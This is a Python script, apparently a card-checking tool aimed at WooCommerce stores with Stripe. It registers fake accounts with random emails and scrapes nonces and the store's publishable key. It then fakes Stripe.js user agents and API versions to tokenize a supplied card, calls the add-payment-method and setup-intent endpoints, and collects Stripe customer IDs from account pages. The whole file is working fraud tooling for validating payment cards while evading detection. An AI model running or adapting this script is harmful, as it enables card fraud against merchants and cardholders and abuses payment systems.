import asyncio, re, sys, random, string, json
import aiohttp, requests

BASE = sys.argv[1]
CARD = (sys.argv[2] if len(sys.argv) > 2 else "4242424242424242|12|30|123").split("|")
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

NONCE = re.compile(r'name="([^"]*nonce[^"]*)"\s+value="([^"]+)"', re.I)
NONCE_J = re.compile(r'"([A-Za-z0-9_]*(?:nonce|Nonce)[A-Za-z0-9_]*)"\s*:\s*"([^"]+)"')
PKS = re.compile(r'pk_(?:live|test)_[A-Za-z0-9]{20,}')
CUS = re.compile(r'cus_[A-Za-z0-9]{6,}')

VARIANT_UA = [
    "stripe.js/1e1c0e4; stripe-js-v3; payment-element",
    "stripe.js/1e1c0e4; stripe-js-v3; woocommerce-payments",
    "stripe.js/1e1c0e4; stripe-js-v3; payment-element; checkout",
    "stripe.js/1e1c0e4; stripe-js-v3; woocommerce-payments; 8.5.0",
    "stripe.js/1e1c0e4; stripe-js-v3; payment-element; checkout; elements",
    "",
]


def nm(body):
    d = {}
    for k, v in NONCE.findall(body) + NONCE_J.findall(body):
        d.setdefault(k.lower(), v)
    return d


def pick(d, *needles):
    for n in needles:
        for k, v in d.items():
            if n in k:
                return v
    return None


def pm(key, ua, ver=None):
    data = {"type": "card", "card[number]": CARD[0], "card[cvc]": CARD[3],
            "card[exp_month]": CARD[1], "card[exp_year]": CARD[2],
            "billing_details[address][country]": "AU", "key": key}
    if ua:
        data["payment_user_agent"] = ua
    if ver:
        data["_stripe_version"] = ver
    r = requests.post("https://api.stripe.com/v1/payment_methods", data=data,
                      headers={"origin": "https://js.stripe.com",
                               "referer": "https://js.stripe.com/"}, timeout=20)
    j = r.json()
    return r.status_code, j.get("id"), (j.get("error") or {}).get("message", "")


async def main():
    email = "".join(random.choices(string.ascii_lowercase, k=10)) + "@gmail.com"
    pw = "Pass" + str(random.randint(100000, 999999)) + "!"
    async with aiohttp.ClientSession(
        timeout=aiohttp.ClientTimeout(total=30, sock_connect=8),
        cookie_jar=aiohttp.CookieJar(unsafe=True), headers={"user-agent": UA},
    ) as s:
        async with s.get(BASE) as r:
            page = await r.text()
        rn = pick(nm(page), "register-nonce")
        async with s.post(BASE, data={"email": email, "account_password": pw,
                                      "woocommerce-register-nonce": rn,
                                      "_wp_http_referer": "/my-account/",
                                      "register": "Register"},
                          headers={"referer": BASE}) as r:
            print("registered:", "customer-logout" in (await r.text()))

        dom = re.match(r"(https?://[^/]+)", BASE).group(1)
        pay = dom + "/my-account/add-payment-method/"
        async with s.get(pay, headers={"referer": BASE}) as r:
            pt = await r.text()

        print("wcpay:", "wc-woocommerce_payments-new-payment-method" in pt,
              "| stripe:", "wc-stripe-payment-method-upe" in pt)
        print("cus on pay page:", CUS.findall(pt)[:3])

        for path in ("/my-account/payment-methods/", "/checkout/"):
            async with s.get(dom + path, headers={"referer": BASE}) as r:
                b = await r.text()
                print(f"{path}: status {r.status} cus {CUS.findall(b)[:3]}")

        key = (PKS.findall(pt) or [""])[0]
        print("\n--- pm matrix ---")
        good = None
        for ua in VARIANT_UA:
            st, pid, err = pm(key, ua)
            print(f"[{st}] ua={ua[:52]!r} -> {pid or err[:70]}")
            if st == 200 and pid and not good:
                good = (pid, ua)
        if not good:
            for ver in ("2024-06-20", "2025-03-31"):
                st, pid, err = pm(key, VARIANT_UA[0], ver)
                print(f"[{st}] version={ver} -> {pid or err[:70]}")
                if st == 200 and pid:
                    good = (pid, VARIANT_UA[0])
                    break
        if not good:
            print("no variant produced a payment method")
            return
        pid = good[0]

        d = nm(pt)
        hdr = {"accept": "application/json, */*; q=0.01",
               "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
               "origin": dom, "referer": pay, "x-requested-with": "XMLHttpRequest"}

        for action, params in (
            ("wc_stripe_create_setup_intent",
             {"_ajax_nonce": pick(d, "createsetupintentnonce"),
              "wc_stripe_nonce": pick(d, "createsetupintentnonce")}),
            ("wc_stripe_create_and_confirm_setup_intent",
             {"wc-stripe-payment-method": pid, "wc-stripe-payment-type": "card",
              "wc_stripe_nonce": pick(d, "createandconfirmsetupintentnonce"),
              "_ajax_nonce": pick(d, "createandconfirmsetupintentnonce")}),
            ("add_payment_method",
             {"payment_method": "stripe", "wc-stripe-payment-method-upe": pid,
              "woocommerce-add-payment-method-nonce": pick(d, "add-payment-method-nonce"),
              "woocommerce_add_payment_method": "Add payment method"}),
            ("add_payment_method",
             {"payment_method": "woocommerce_payments",
              "wc-woocommerce_payments-new-payment-method": pid,
              "woocommerce-add-payment-method-nonce": pick(d, "add-payment-method-nonce"),
              "woocommerce_add_payment_method": "Add payment method"}),
        ):
            async with s.post(f"{dom}/?wc-ajax={action}", data=params, headers=hdr) as r:
                b = await r.text()
                print(f"\n=== {action} === {r.status} {r.headers.get('content-type')}")
                print(b[:300].replace("\n", " "))


asyncio.run(main())